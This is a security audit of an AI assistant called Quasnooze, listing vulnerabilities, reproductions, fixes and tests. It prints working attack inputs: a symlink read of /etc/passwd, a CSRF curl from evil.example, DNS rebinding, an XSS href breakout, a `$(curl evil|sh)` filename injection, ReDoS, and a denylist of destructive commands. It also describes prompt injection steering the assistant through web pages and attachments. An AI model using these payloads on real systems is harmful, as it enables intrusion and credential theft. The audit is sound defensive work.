# Security & robustness audit

**Subject:** Quasnooze v1.0 — commit `5242ea2`
**Date:** 30 October 2026
**Method:** black-box probing of a running instance, then white-box reading of the code paths the probes implicated
**Environment:** Linux (x86-64 sandbox), Node.js v20.20.2, `LLM_PROVIDER=mock`, zero runtime dependencies, no reverse proxy, `QUASNOOZE_KEY` deliberately left empty so the HTTP surface could be reached without a credential

---

## Follow-up: dangling workspace symlinks

`resolveInWorkspace` now refuses dangling or unresolvable symlinks instead of
interpreting them as missing path components. Previously `write_file` could
follow a dangling link to create a file outside the workspace. Regression
coverage exercises the write tool and a dangling intermediate component. This
is still path-based validation, not an OS sandbox: a local process racing to
replace path components between validation and use remains a residual risk.
This hardening does not implement the reversible file actions in issue #129.

## Follow-up: claims are checked against receipts (issue #136)

`src/guard.js` caught the wrong *kind* of claim: a tool ran, so "I moved the
files" counted as evidenced even when twelve were asked for and three landed.
`src/agent/receipts.js` adds the missing half and touches no existing guard rail:
one receipt per tool call, built from the tool's own per-operation record (the
batch file tools now return `requested`/`applied`/`failed`/`notRun` as data, so a
count is never parsed out of prose), one optional correction turn with tools
withheld, and a visible footer stating per-step truth.

Two new probes run in `npm run audit`:

- `receipts-refuse-inflated-claims` — a reply claiming twelve over a batch that
  recorded three is refused; a partial batch summarised as "everything is done"
  is refused; a truthful partial report is not flagged; the ledger exposes no
  way to add a receipt or act.
- `plan-is-not-authority` — a plan is shown for a three-call turn and says it is
  not an approval; `shell` is still in `DANGEROUS`, and a file action is still
  `act`-tier, so a plan cannot widen what a call may do.

Residual risk, stated rather than papered over: a reply can still be vague
without being wrong ("done" over a partial batch with no countable noun escapes
the count check and falls back to the action-claim heuristic), and receipts do
not stop the tool loop on a contradicted action — that belongs to `skill-01`.

## Follow-up: local task ledger and truthful verification receipts (issue #145)

`src/agent/ledger.js` grows from the append-only run ledger into a durable,
bounded per-task ledger: versioned records keyed to session and task, with an
approved plan revision, phase, scoped steps and redacted execution receipts
(command identity, cwd, exit status, timestamp and bounded output digest).
It persists atomically (tmp + fsync + rename) in owner-only local storage
(`task-ledger.json`, mode 0600) with configurable retention
(`QUASNOOZE_LEDGER_RETENTION_DAYS`, default 30) and deletion; secrets and raw
output are never recorded — a receipt stores a sha256 digest, not the bytes.
A task that was executing when the process died comes back `paused` (owner
epoch + lease check) and needs a fresh, session-bound approval before anything
runs again; started steps are never replayed. A completion claim is blocked or
marked unverified when receipts are absent, stale (older than 24h or predating
the current plan revision) or failing. Two sessions cannot access or approve
each other's records, and no network transmission is added (no fetch, no HTTP
import — the ledger is a local file).

This change touches none of the existing guard rails: the approval gate,
workspace sandbox, `screenCommand()`, host/origin validation and the honesty
guard are unchanged. Task-ledger approvals authorise starting a plan and
nothing else; every tool inside still meets the risk classifier and the
approval gate. Guarded by `test/agent-ledger.test.js` (22 tests: versioning
and session keying, redaction, atomic owner-only persistence, crash-to-paused
with no replay, blocked/unverified completion, session isolation, retention,
resume revalidation, no-network).

Residual risk: the ledger is a record, not a lock — a local process can edit
`task-ledger.json` directly, and a receipt proves what the tool reported, not
that the world agrees (that is the read-back's job, in `src/verify.js`).
Retention is age-based on `updatedAt`, not a legal hold.

## Follow-up: voice macro pre-approval (issue #140)

`src/macros.js` and the agent tool loop add owner-written `run_macro` chains and
exact-phrase routing. This **touches the approval gate**: `preapproved:true`
waives the outer prompt only for non-dangerous calls and enumerated reversible
window, URL, reminder and volume/media actions. Destructive calls remain
approval-required on every step, fresh-consent tools retain their per-call gate,
third-party tools never inherit macro approval, and unattended runs cannot
invoke macros. Workspace sandbox enforcement, `screenCommand()`, host/origin
validation and the honesty guard are unchanged; macro execution reuses those
existing checks. The macro file itself must be outside the workspace, and
macro trace entries, receipts and a model-free transcript reply make each
expanded step and any stop condition visible. Guarded by
`test/macros.test.js` and read-only macro coverage in `test/tool-inventory.test.js`.

Residual risk: a macro file is owner authority, not a sandbox; shell or other
tools can still affect the machine after their normal approval, and replacing
the file requires a restart to take effect.

## Follow-up: numeric interpretation read-back (issue #158)

Successful numeric `remind`, `add_task` and `remember` calls now append a
deterministic read-back and keep a bounded, ten-minute, session-scoped invitation
to correct it. `wrong` opens an edit prompt; the next value updates the original
record id through the ordinary tool pipeline, so no duplicate reminder, task or
memory fact is created. Invalid or missing originals fail directly instead of
falling through to a model that could guess or duplicate the action.

This touches **none of the existing guard rails**: the approval gate, workspace
sandbox, `screenCommand()`, host/origin validation and honesty guard are
unchanged. The three tools remain non-dangerous, corrections still pass their
normal policy/harness/verification path, and unattended turns cannot enter the
interactive correction flow. Pending state lives only in the local session file,
expires automatically, and is never added to telemetry. The speech corpus is
unchanged; the runner reports read-back coverage separately and keeps wrong-digit
transcripts as command-accuracy misses. Guarded by
`test/numeric-confirmation.test.js`,
`test/numeric-confirmation-no-fast-path.test.js` and
`test/speech-accuracy.test.js`.

Residual risk: the read-back shows what the recogniser supplied, not what the
speaker intended. A person who does not challenge it still gets the misheard
number, and the offline corpus cannot measure whether real users notice or
correct it.

## Why this document exists

The repository shipped with 35 passing tests and a green CI run. Then I stopped trusting
the test suite and started attacking the thing from the outside — because **tests written
by the author of the code inherit the author's blind spots**. They test what you thought
about. An adversary tests what you didn't.

That turned out to be the right instinct: six real defects were live in that green build,
including two that let an attacker read files outside the workspace and one that let any
website the user visits drive their personal assistant.

Everything below is reproducible with the commands given. None of it is theoretical, and
none of it is "fixed by documentation" — each finding has a code change and a regression
test that fails on the old code. Test counts were 35 before this audit and 91 after; **27 of
those 91 tests fail against `5242ea2`.**

---

## Result at a glance

| # | Finding | Severity | Status |
|---|---------|----------|--------|
| 1 | Sandbox escape: symlink in the workspace read `/etc/passwd` | **Critical** | Fixed + tested |
| 2 | Every shell command inherited `QUASNOOZE_KEY`, `TELEGRAM_TOKEN`, `OPENAI_API_KEY` | **Critical** | Fixed + tested |
| 3 | Any website could drive the assistant and read replies back (CSRF, no Origin check) | **High** | Fixed + tested |
| 4 | DNS rebinding: `Host: attacker.example` reached the API | **High** | Fixed + tested |
| 5 | Panel markdown renderer allowed attribute injection → XSS from model output | **High** | Fixed + tested |
| 6 | Command screen missed 9 of 18 catastrophic payloads | **Medium** | Fixed (partially — see residual risk) + tested |
| 7 | Timed-out shell command orphaned grandchildren that ran forever | **Medium** | Fixed + tested |
| 8 | Malformed JSON body answered `200` instead of `400` | Low | Fixed + tested |
| 9 | 3 MB body and `%zz` in a path each produced `500` | Low | Fixed + tested |
| 10 | **Second pass (2026-10-31).** `screenshot` interpolated a filename into a shell string → arbitrary command execution | **Critical** | Fixed + tested |
| 11 | `grep` compiled a model-supplied regex with no bound → event-loop DoS | **Critical** | Fixed + tested |
| 12 | Approval prompts showed argument *names*, not values | **High** | Fixed + tested |
| 13 | A cookie was ambient authority for `/api/*`; CORS reflected any loopback port | **High** | Fixed + tested |
| 14 | "yes" in the web panel answered the approval **and** started a second agent turn | **High** | Fixed + tested |
| 15 | Credential stores (`~/.ssh`, `~/.aws`) were readable when the workspace was `$HOME` | **High** | Fixed + tested |
| 16 | A reminder could be delivered twice when a tick outlived the 15 s interval | **Medium** | Fixed + tested |
| 17 | A model stream that closed early was stored as a complete answer | **Medium** | Fixed + tested |
| 18 | The honesty guard flagged emails/URLs quoted from an attachment as invented | **Medium** | Fixed + tested |
| 19 | An approval could be answered by a *different* conversation on the same channel | **Medium** | Fixed + tested |
| 20 | Pending attachments were process-global: any client could consume or evict another's | **Medium** | Fixed + tested |
| 21 | The context window was unmanaged — on overflow Ollama drops the system prompt first | **Medium** | Fixed + tested |
| 22 | Typed input could target the wrong window or a credential field without a fresh approval | **Critical** | Prevented by native dry-run binding, per-keystroke focus checks, credential-field refusal, mandatory fresh approval and abort counts + tested |

Severity here means: *given the intended deployment — a personal assistant you message all
day, with shell access to your machine and an LLM reading untrusted text.* Under that
threat model, "a webpage can POST to localhost:7777" is not theoretical.

---

## How the audit was run

Six probe classes, in increasing order of effort:

1. **Path containment probes** — symlinks, `../`, encoded traversal, absolute paths, both
   through `resolveInWorkspace()` directly and through the `read_file` / `write_file` tools.
2. **Command-screen sweep** — 18 payloads spanning destructive filesystem operations,
   privilege operations, remote-code-execution one-liners, and process bombs, each passed
   to `screenCommand()` and compared against the intent of the denylist.
3. **Process lifecycle** — a command that spawns a background child, forced to hit the
   timeout, then `pgrep` afterwards to see what survived.
4. **Injection probes** — five markdown/HTML payloads through the panel's `md()` renderer,
   extracted from `public/index.html` so the test exercises the shipped function rather
   than a copy.
5. **HTTP surface** — forged `Origin`, forged `Host`, malformed JSON, 3 MB body, `%zz`,
   `..%2f` static traversal, unknown endpoints, unsupported methods, 8 concurrent chats.
6. **Fault injection and load** — corrupt every JSON store on disk and reboot; time the
   hot endpoints and the tools, including with 300 sessions on disk.

Each finding below lists what I did, what came back, why it matters, what changed, and the
test that now guards it.

---

## 1. Sandbox escape through a symlink — Critical

**What I did**

```js
resolveInWorkspace('etclink/passwd')   // etclink -> /etc, created inside the workspace
```

**What came back**

The check passed, the path resolved to `/tmp/auditws/etclink/passwd`, and
`read_file` returned the real contents of `/etc/passwd`:

```
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
```

**Why it matters**

The workspace boundary is the single guarantee that makes shell-adjacent tools tolerable.
It was enforced lexically — `relative(root, absolutePath)` — which is a *string* comparison.
A symlink is a *filesystem* fact. A model following instructions from a poisoned web page
or a pasted file could create the link itself with `shell` (`ln -s /etc etclink`) and then
read anything: SSH keys, browser profiles, cloud credentials, `/etc/shadow` on an
unprivileged account.

This is the archetypal "the guard is a sign, not a wall" bug, and the fix is the
archetypal answer: ask the filesystem where the path actually points.

**What changed** — `src/tools.js`

`resolveInWorkspace()` now canonicalises through `realpathSync()` on the deepest existing
ancestor (so a not-yet-created file is still checked against its real parent), then
re-applies the containment test to the canonical paths of both the target and every allowed
root. The lexical check stays first, purely so the error message can distinguish
"you typed `../`" from "a symlink points outside". A symlink that stays *inside* the
workspace still works, which matters for legitimate `node_modules`-style layouts.

**Guarded by** — `test/audit.test.js`: *a symlink pointing outside the workspace is
refused*, *read_file does not leak a file through a workspace symlink*, *write_file cannot
be aimed outside the workspace through a symlink*, *a symlink to a directory inside the
workspace still works*, *plain ../ traversal is still refused*.

**Residual risk** — TOCTOU: between the realpath check and the `open()`, a symlink could in
principle be swapped. Closing that needs `O_NOFOLLOW`/`openat` semantics, which Node does
not expose portably. In practice the attacker would need concurrent local code execution,
at which point they do not need the agent. Documented, not fixed; the honest answer.

---

## 2. Every tool command inherited the assistant's secrets — Critical

**What I did**

```js
runShell('env | grep -E "TOKEN|KEY|SECRET"')
```

**What came back**

```
QUASNOOZE_KEY=...
TELEGRAM_TOKEN=...
OPENAI_API_KEY=...
```

**Why it matters**

`runShell` passed `{ ...process.env }` to the child. So *any* command the agent ran — a
test suite, a `git` hook in a cloned repo, a `postinstall` script, or a command suggested by
a poisoned web page — could read the bot token and the model API key in one line and POST
them anywhere. The approval gate does not help: the human approves `npm install`, not the
credential exfiltration buried in it. This defeated the "bring your own key" model entirely,
because the attacker never had to steal the key — the agent handed it over.

**What changed** — `src/tools.js`

`childEnv()` builds the child environment by filtering out anything matching
`TOKEN|SECRET|PASSWORD|PASSWD|CREDENTIAL|PRIVATE_KEY|API_KEY|_KEY|SESSION|COOKIE`
(case-insensitive), then sets `PINCH=1`. `PATH`, `HOME`, locale and everything else that
makes commands work survives. When a build genuinely needs a credential, it can be
re-admitted by name:

```bash
QUASNOOZE_ENV_PASSTHROUGH=NPM_TOKEN,GITHUB_TOKEN
```

Opt-in and named, rather than all-or-nothing and silent.

**Guarded by** — *childEnv strips credential-shaped variables*, *a shell command cannot read
the assistant's secrets*, *QUASNOOZE_ENV_PASSTHROUGH re-admits a named variable*.

**Residual risk** — the filter is name-based. A secret stashed in a variable called
`CONFIG_BLOB` is still passed. That is why Quasnooze's own config lives in `.env` (read by the
parent, never exported to children) and why the docs pair this with "don't park secrets in
the assistant's environment".

---

## 3. Any website could drive the assistant — High

**What I did**

```bash
curl -X POST http://127.0.0.1:7777/api/chat \
  -H 'Origin: https://evil.example' \
  -H 'content-type: application/json' \
  -d '{"text":"..."}'
```

**What came back**

`200`. The tool ran. And the response carried:

```
access-control-allow-origin: https://evil.example
```

— the request's own `Origin` echoed back, which is the exact condition a browser needs to
hand the response body to the calling page.

**Why it matters**

Two failure modes stacked. Without an `Origin` check, a malicious page can fire
`fetch('http://127.0.0.1:7777/api/chat', {mode:'no-cors', ...})` at the loopback interface
of anyone running Quasnooze — the browser will deliver it. With the reflected ACAO, it becomes a
*readable* cross-origin request, so the attacker sees the reply: files, memory, whatever the
assistant says. Worse, if a dangerous action is pending, the same page can answer
`{"text":"yes"}` and the approval gate is bypassed by the attacker, not the owner.

The API being "local" is not a defence. Loopback is reachable from every page in the
browser; that is precisely what CSRF is.

**What changed** — `src/server.js`

An `originAllowed()` check runs before routing:

- a browser-supplied `Origin` must resolve to a name in the allowlist (`localhost`,
  `127.0.0.1`, `[::1]`, every LAN address Quasnooze advertises, plus `QUASNOOZE_ALLOWED_HOSTS`);
- the opaque `null` origin is refused;
- requests with **no** `Origin` still work — `curl`, the CLI and native clients don't send
  one, and refusing them would be security theatre that breaks tooling;
- ACAO is only ever set to an origin that passed the check. Never reflected blindly.

**Guarded by** — *a foreign Origin cannot drive the assistant*, *a foreign Origin never gets
an Access-Control-Allow-Origin header*, *an opaque sandbox Origin is refused*, plus the
positive controls *a same-origin browser request is allowed* and *a request with no Origin
is allowed*.

---

## 4. DNS rebinding reached the API — High

**What I did**

```bash
curl http://127.0.0.1:7777/api/health -H 'Host: attacker.example'
```

**What came back**

`200`.

**Why it matters**

Rebinding is the attack the Origin check alone does not stop: the attacker's domain
resolves to `127.0.0.1`, so the browser thinks it is same-origin with `attacker.example` and
sends `Origin: http://attacker.example` — which the naive fix above would also accept. The
`Host` header is the tell, because it is the name the browser actually asked for.

**What changed** — `src/server.js`

`Host` is validated against the same allowlist, before anything else runs. Wildcards are
supported for proxies and tunnels — `QUASNOOZE_ALLOWED_HOSTS='*.trycloudflare.com'` — and the
matcher refuses `evil.com.attacker.net` style suffixes, which a naive `endsWith` would let
through. Also: the request URL is now parsed against a constant base, so a forged `Host` can
never influence how Quasnooze interprets its own path.

**Guarded by** — *a Host header that is not this machine is refused*, *a DNS-rebinding
attempt is refused even with a matching Origin*, *loopback and LAN names are still accepted*.

**Note on deployment** — this is exactly what caught the sandbox preview during this audit:
the preview proxy's hostname was refused until it was added to `QUASNOOZE_ALLOWED_HOSTS`. That
is the feature working. The refusal message names the variable to change.

---

## 5. XSS in the panel's markdown renderer — High

**What I did**

```js
md('[x](https://a.example/"onmouseover="alert(1))')
```

**What came back**

```html
<a href="https://a.example/"onmouseover="alert(1)" target="_blank" ...>x</a>
```

The quote inside the URL closed the `href` attribute and opened a real event handler.

**Why it matters**

The renderer escaped `&`, `<`, `>` — but not `"` — *before* capturing the URL, so the quote
survived into the attribute. Model output is not trusted input: the assistant reads web
pages, files and messages, and a prompt injection can put a crafted link in a reply. The
panel is served from the origin that holds the API key and the SSE stream, so a payload
there is not a defaced page — it is the whole assistant.

Worth noting what was *fine*: raw HTML in replies was correctly escaped (three of five
payloads were already inert), and `javascript:` links never matched the `https?://` pattern.
The bug was narrower than "no escaping" — and a test suite that only checked
`<script>` would have missed it.

**What changed** — `public/index.html`

The replacement callback now parses the URL with `new URL()`, allows only `http:`/`https:`
(anything else degrades to plain text), re-serialises it, and percent-encodes
`" ' < >` before insertion. Links also carry `rel="noopener noreferrer"`.

**Guarded by** — *md() neutralises an attempt to break out of the href attribute* (which
parses the emitted tag and asserts the attribute names are exactly
`href rel style target`), *md() refuses javascript: and data: URLs*, *md() escapes raw HTML
in model output*, *md() still renders ordinary links and bold text*, *rendered links can
never reach back into the opener*.

---

## 6. The command screen missed 9 of 18 payloads — Medium

**What I did**

Ran 18 payloads through `screenCommand()`:

| Payload | Before | After |
|---|---|---|
| `rm -rf /` | blocked | blocked |
| `rm -rf /*` | blocked | blocked |
| `rm -rf ~` | blocked | blocked |
| `rm -rf $HOME` | **allowed** | blocked |
| `rm -rf ${HOME}` | **allowed** | blocked |
| `rm -rf ..` | **allowed** | blocked |
| `rm -rf .` | **allowed** | blocked |
| `find / -delete` | **allowed** | blocked |
| `find / -name '*.log' -delete` | **allowed** | blocked |
| `curl … \| sh` | **allowed** | blocked |
| `wget -qO- … \| bash` | **allowed** | blocked |
| `dd if=/dev/zero of=/dev/sda` | blocked | blocked |
| `mkfs.ext4 /dev/sda1` | blocked | blocked |
| fork bomb | blocked | blocked |
| `shutdown -h now` | **allowed** | blocked |
| `echo x > /etc/passwd` | allowed | allowed, **flagged** (outside workspace) |
| `chmod -R 000 /home` | **allowed** | allowed, **flagged** — not fatal enough to block, risky enough to name |
| `git push --force` | allowed | allowed — irreversible on the remote, but not destructive locally; the human sees the command |
| `npm publish` | allowed | allowed — same reasoning: publishing is a decision, not an accident |

**Why it matters**

`rm -rf $HOME` is `rm -rf ~` spelled differently, and it went straight through: the regex
matched literal `/` and `~`, not the shell's expansion of them. `find / -delete` deletes a
filesystem without ever invoking `rm`. `curl | sh` is the standard delivery vehicle for
malware. These are not exotic.

**What changed** — `src/tools.js`

- the denylist now covers `$HOME`/`${HOME}`/`.`/`..`, `find / … -delete`, pipe-to-interpreter
  (`curl|sh`, `wget|bash`, and the `python`/`node`/`perl` variants), `chmod -R 777|000 /`,
  `chown -R … /`, `shutdown|reboot|halt|poweroff`, and keeps the original rocket-fuel cases;
- **and** `describeEscapes()` reports absolute paths in the command that fall outside the
  workspace. The agent surfaces them in the approval prompt:

  ```
  run: cat /etc/shadow      ⚠ outside workspace: /etc/shadow
  ```

  so the human decision is informed rather than blind.

**Why it is only Medium** — because it is a denylist, and denylists are structurally
incomplete. Obscuring a path (`rm -rf $(echo L2hvbWU=|base64 -d)`) will always get past a
regex. The fix is therefore honest about layers: **the screen is a smoke alarm, the approval
gate is the fire door, and the env scrub is the safe.** Quasnooze does not claim the screen is a
sandbox.

**Guarded by** — 15 *screen blocks* tests and 9 *screen allows routine work* tests, which
exist so a future "tightening" cannot silently break `rm -rf node_modules`.

**Residual risk** — an obfuscated command still reaches the human for approval. That is the
designed last line of defence, and it depends on the human reading the command. Quasnooze does
not pretend otherwise; the panel shows the exact command, with no truncation, and flags
paths outside the workspace.

**Later change, 2026-11-01 — risk tiers.** Approval fatigue is its own vulnerability: a person
who approves 60 prompts a day approves the 61st without reading it, which defeats this control
more reliably than any obfuscation. `src/risk.js` (commit range ending `91873665`) adds a
classifier that lets a command skip the gate **only** when it is proven read-only: fixed
allowlist of eight reader programs, no shell metacharacters, every path resolved inside the
workspace, `cwd` inside it too. Anything unrecognised is `act` and asks as before. `git diff` /
`git show` are excluded because textconv can execute repository code. Note the direction of the
trade: this **widens** what runs unattended by exactly the set of commands that cannot write,
and the fifteen *screen blocks* tests plus ten attack-vector tests in `test/risk.test.js` are
what keep that set from growing quietly. The screen itself is unchanged and is still not a
sandbox.

---

## 7. Timed-out commands left grandchildren running — Medium

**What I did**

```js
runShell('sh -c "sleep 45 & echo spawned; wait"', { timeoutMs: 1200 })
```

**What came back**

`killed: true`, and one second later a `sleep 45` was still running and still `pgrep`-able.
The timeout killed the shell, not the process group, so anything it had spawned was
reparented to init and ran to completion.

**Why it matters**

Every `timeoutMs` cap was decorative for anything that backgrounded work — a dev server, a
watch loop, a `npm run` with workers. Worse, the surviving child kept the parent's stdio
pipes open, so `runShell`'s promise **never settled at all**: the tool call hung until the
orphan exited on its own, which is why the first full run of the new test file hung the
entire test runner instead of reporting a failure. A leaked process that also hangs its
parent turns a timeout into an outage — and, for `npm run audit` below, turns a monitor into
a thing that reports "fine" while it waits.

**What changed** — `src/tools.js`

Children are spawned `detached` (own process group, POSIX; unchanged on Windows, where the
notion does not exist), and the timeout kills the **group** with `process.kill(-pid, 'SIGKILL')`,
falling back to the single pid if the group is already gone.

**Guarded by** — *a timeout kills the whole process tree, not just the shell* (runs a
uniquely-named script, forces a timeout, then asserts `pgrep` finds nothing), and *runShell
still returns output for commands that finish in time*. `npm run audit` additionally races the
probe against a hard ceiling, so a future regression that hangs instead of leaking is
reported as a failure rather than waited out.

---

## 8–9. HTTP semantics — Low

| Probe | Before | After |
|---|---|---|
| `POST /api/chat` with `{oops` | `200`, body silently treated as prompt text | `400 {"error":"body must be JSON"}` |
| 3 MB JSON body | `500` | `413 {"error":"body larger than 2000 KB"}` |
| `GET /api/%zz` | `500` (URIError escaped the handler) | `404` — a clean 4xx, never a 5xx |
| `GET /..%2f..%2f..%2fetc%2fpasswd` | `500` | `404`, nothing read |
| `GET /api/nope` | `404` | `404` |
| `PUT /api/chat` | `404` | `404` |

**Why it matters** — a `500` is a stack-trace-shaped hint that the parser is brittle, and
"malformed JSON is a prompt" quietly let any client inject text with a broken request. None
of these are exploitable alone; together they are the difference between a service that
degrades cleanly and one that panics.

**What changed** — `src/server.js`: an `HTTPError` type with status codes, JSON body parsing
that refuses rather than guesses, and a top-level guard so no thrown error can escape as an
unhandled rejection. Cookie decoding can no longer throw either. The request URL is parsed
against a constant base and inside the try/catch.

**Guarded by** — *malformed JSON is rejected with 400*, *an oversized body is rejected with
413*, *malformed percent-encoding is a 4xx, never a 500*, *a static path traversal attempt
cannot read /etc/passwd*, *an unknown endpoint is a clean 404*.

---

## What actually held up

An audit that only lists failures is not an audit, it is a hit piece. These were attacked
and did not break:

| Probe | Result |
|---|---|
| Corrupt `sessions/*.json`, `memory.json`, `reminders.json`, then boot | Boots. Bad records are skipped, not fatal; `/api/session/broken` returns `[]`, `/api/memory` returns `{}` |
| Static traversal (`..%2f`, absolute paths, encoded) | Refused; `public/` boundary held (only the *status code* was wrong) |
| Raw HTML / `<script>` in model output | Escaped in the panel |
| `javascript:` / `data:` links in model output | Inert — the renderer only ever matched `https?://` |
| 8 concurrent chats | All 8 persisted; no lost writes |
| Denied approval | The command genuinely did not run (no file created) |
| Honesty guard | Flagged `action-without-evidence` and `invented-email` on fabricated replies |
| Reminder round-trip | Stored, survived a clock rewind, fired through the scheduler |
| Secrets in the repository | `git grep` found none; `.env` is ignored |
| Session id sanitation | Traversal-shaped ids normalised to safe filenames |

Performance, measured in this environment (mock brain, warm process, single thread):

| Operation | Time |
|---|---|
| `GET /api/health` (incl. connection setup) | 39 ms |
| `GET /` (panel HTML, 1 file) | 4.6 ms |
| `GET /api/sessions` (301 sessions, 2.4 MB on disk) | 13.5 ms |
| `POST /api/chat` one mock turn, streamed | 9.3 ms |
| `calculator` ×1000 | 6.8 ms total |
| `grep` over `src/` | 6.1 ms |
| `shell` spawn + echo round-trip | 6.6 ms |
| `resolveInWorkspace` (now with `realpath`) ×1000 | 40 ms total (0.04 ms each) |

The `realpath` fix costs 40 microseconds per tool call. That is the entire price of closing
finding 1.

---

## How to reproduce this audit

```bash
git clone https://github.com/Quasynvo/Quasnooze && cd Quasnooze
npm install --omit=dev         # zero dependencies; this just writes nothing

# the whole suite, including every regression test above
node --test

# the same probes, as a runnable self-check (this is what CI runs nightly)
npm run audit

# see the regressions fail against the pre-fix code:
git stash push src/ public/
node --test --test-force-exit test/audit.test.js test/http-surface.test.js
git stash pop
```

`npm run audit` is the monitor: the probes listed in this document, no model, no network,
about two seconds. Against `5242ea2` it reported **7 failures of the 14 it ran then**;
against the current tree every probe passes.
It is the same evidence as the tests, packaged so that anyone can point it at their own
install — and so a scheduled job can point it at `main` every night, because a guarantee
that was true in October is not a guarantee in March.

Before the fixes, that stashed run produced 27 failures — and, on the process-lifecycle
test, did not terminate at all. After them: 91 tests, 91 passing, 0 failing.

---

## Residual risk register — what is still true after the fixes

Honesty is the feature. These are known, accepted, and documented rather than hidden:

| Risk | Why it remains | Mitigation |
|---|---|---|
| The command screen is a denylist | Obfuscation always wins against pattern matching | Approval gate shows the exact command; outside-workspace paths are flagged; `QUASNOOZE_AUTO_APPROVE` is off by default |
| Approval depends on a human reading | Social engineering, approval fatigue | The prompt shows the full command, never truncated; dangerous tools are a fixed list of 4 |
| No OS-level sandbox | No containers, no seccomp, no chroot — zero-dependency by design | Documented plainly; "run it as a user you wouldn't mind losing" is the advice, and it is in `docs/SECURITY.md` |
| TOCTOU between `realpath` and `open` | Node exposes no `O_NOFOLLOW`-portable open | Requires concurrent local code execution, which already implies compromise |
| Prompt injection through tool output | Anything the model reads can steer it | Guard audits replies for unbacked claims; dangerous tools still need approval; the env scrub limits what a command can reach |
| Prompt injection through an **attachment** | A document is untrusted text by definition. An attached PDF or a screenshot can contain instructions, and closing that completely would require not reading documents | Text is wrapped in `<untrusted-document>` and the model is told to quote embedded instructions back rather than act on them. Nothing in an attachment can run anything: the extractor never shells out, never writes to disk, and the approval gate still stands between the model and every dangerous tool. Tested in `test/attachments.test.js`, not proven |
| Shell commands can still read world-readable system files | Confinement is by workspace *path*, not by privilege | Paths outside the workspace are surfaced in the approval prompt |
| `QUASNOOZE_ENV_PASSTHROUGH` re-admits chosen secrets | Needed for real builds | Explicit, per-name opt-in |
| No TLS in the built-in server | A local-first tool should not ship certificate management | Put it behind a proxy if you expose it; `QUASNOOZE_ALLOWED_HOSTS` covers the hostname, not the transport |
| WhatsApp channel (unofficial) | Not the official API | Off by default; ToS and ban risk documented in `docs/CHANNELS.md` |
| Relative `cd ../../..` is not flagged by `describeEscapes` | It cannot be resolved lexically at all | The command itself is shown to the human at the approval prompt |
| The shell screen is a denylist | An infinite space of shell syntax | Documented; the approval gate is the control, and it now shows argument values |
| `grep` costs up to 3 s before it is killed | A worker thread per call | Bounded, and the message explains it |
| An MCP server is arbitrary code with your user's permissions | That is what MCP is | Off by default, named in `.env`, every tool gated behind the approval prompt unless you explicitly trust the server; its output is labelled untrusted |
| An MCP server is spawned with a scrubbed environment | Third-party code should not see your keys | `QUASNOOZE_ENV_PASSTHROUGH` re-adds a specific name if a server genuinely needs one |
| An approval prompt can still be answered by anyone who can reach the panel | Single-user product; the key gates the panel | Keep `QUASNOOZE_KEY` set on anything but loopback |
| Telemetry records timings and counts, not message text | Deliberate: a log of every question is a second copy of your conversations | `data/telemetry.ndjson` is plain text; delete it any time |
| A scheduled run acts with nobody watching | A timer is not a person; the approval prompt has no reader at 3am | Unattended turns **refuse** every dangerous tool before the approval gate, and cannot create further schedules. See *Scheduled runs: the risk is the missing human* |
| A schedule reads untrusted text unattended | Reading documents is what makes the feature useful | With every machine-changing tool refused, injected instructions have nothing to reach; `QUASNOOZE_SCHEDULED_RUNS=0` is a one-variable kill switch |
| A citation can name a real source that does not support the sentence | Checking that `[2]` names something the turn fetched is syntactic; checking that source 2 *says* it is a semantic judgement no cheap check makes | The registry stops invented numbers, and the footer lists only what the reply cited, so a reader can open the source and see for themselves. The reply is evidence-backed, not evidence-verified — `docs/GUIDE.md` says this in the user's words |
| A file action could destroy the only copy, or a batch could half-run with no record of which half | A journal around `rename` is not a lock: a local process can move files between the check and the call | `move_path`/`rename_path`/`trash_path` only ever `rename()` — trash is a move into `.quasnooze-trash`, overwrite trashes the old destination first, and `src/tools.js` carries no unlink at all. Every mutation is journaled write-ahead (source, destination, timestamp, turn id, batch id) through `src/store.js`, the approval preview names every operation in the plan before it runs, cross-root moves are refused rather than copied, and `undo_last` reverses a whole batch — or a partial one — reporting exactly what it restored. Probed by `file-actions-undo` in `npm run audit` and by `test/tools.test.js` / `test/hardening.test.js` |

---

## 10–18. Second pass, 2026-10-31

A full review of the source — not the README — found two exploitable defects and six
correctness ones. Every entry below was **reproduced before it was fixed**, and each has a
regression test in `test/hardening.test.js` written from the reproduction rather than from
the patch.

### 10. Command injection through `screenshot` — Critical

`screenshot` built a command string from a workspace-validated path:

```js
const cmd = `screencapture -x "${target}"`;
const res = await runShell(cmd, { timeoutMs: 15_000 });   // spawn(..., { shell: true })
```

Double quotes do not stop `$( )` inside them. `resolveInWorkspace` proves a path is *inside
the workspace*; it says nothing about shell metacharacters, and `shot$(curl evil|sh).png` is
a legal filename in there. The tool then reported "could not take a screenshot", which is
what made it invisible.

Reproduced: a file created outside the workspace by the payload, while the tool reported
failure. The Windows branch was worse — it interpolated into a PowerShell `-Command` string.

**Fix.** `runProgram()` runs a binary with an argv array and `shell: false`; the screenshot
path picks a candidate list and tries them in order. On Windows the path travels in an
environment variable, never in the script text. `checkFilename()` refuses `$`, backtick,
`|`, `;`, `&`, `<`, `>` and newlines before anything is run — defence in depth, not the fix
itself.

### 11. A model-supplied regex could wedge the process — Critical

`grep` did `new RegExp(pattern, "i")` where `pattern` came from the model. Node has no
regex timeout, and this ran on the main thread. `^(a+)+$` against a line of `a`s ending in
`!` is exponential: the call never returned, and **the whole assistant froze** — every
channel, the SSE stream, the scheduler.

**Fix.** The scan runs in `src/grep-worker.js`, terminated after 3 s. The model gets an
actionable message ("avoid nested quantifiers like `(a+)+`") because a model told
"too expensive" will simplify, while a model that gets silence retries.

### 12. The human gate could not see what it was approving — High

`describeCall` fell back to `name(key, key, key)`, so the prompt for `screenshot` read
`screenshot(path)` and showed the word "path" — while the value was the payload. The
approval gate is the load-bearing control in this design; a gate that withholds the argument
is a formality.

**Fix.** Values are shown, truncated to 120 characters, with shell metacharacters called out.

### 13. A cookie was ambient authority — High

`hostnameOf()` compared hostnames, not ports, so `http://127.0.0.1:9999` counted as an
allowed origin — and any page on any loopback port, including a stray dev server or a
postinstall script, was sent our cookie and received a reflected `Access-Control-Allow-Origin`.
That is read access to `/api/session/*` (every conversation) and `/api/memory`.

**Fix.** `/api/*` accepts the key as a header or query parameter only; the cookie now exists
solely to load the static page, and is `HttpOnly; SameSite=Strict`. CORS reflects an Origin
only when host **and port** match this server. Boot also refuses to be quietly open: no key
plus the default wildcard bind now narrows to loopback and says how to get the phone back.
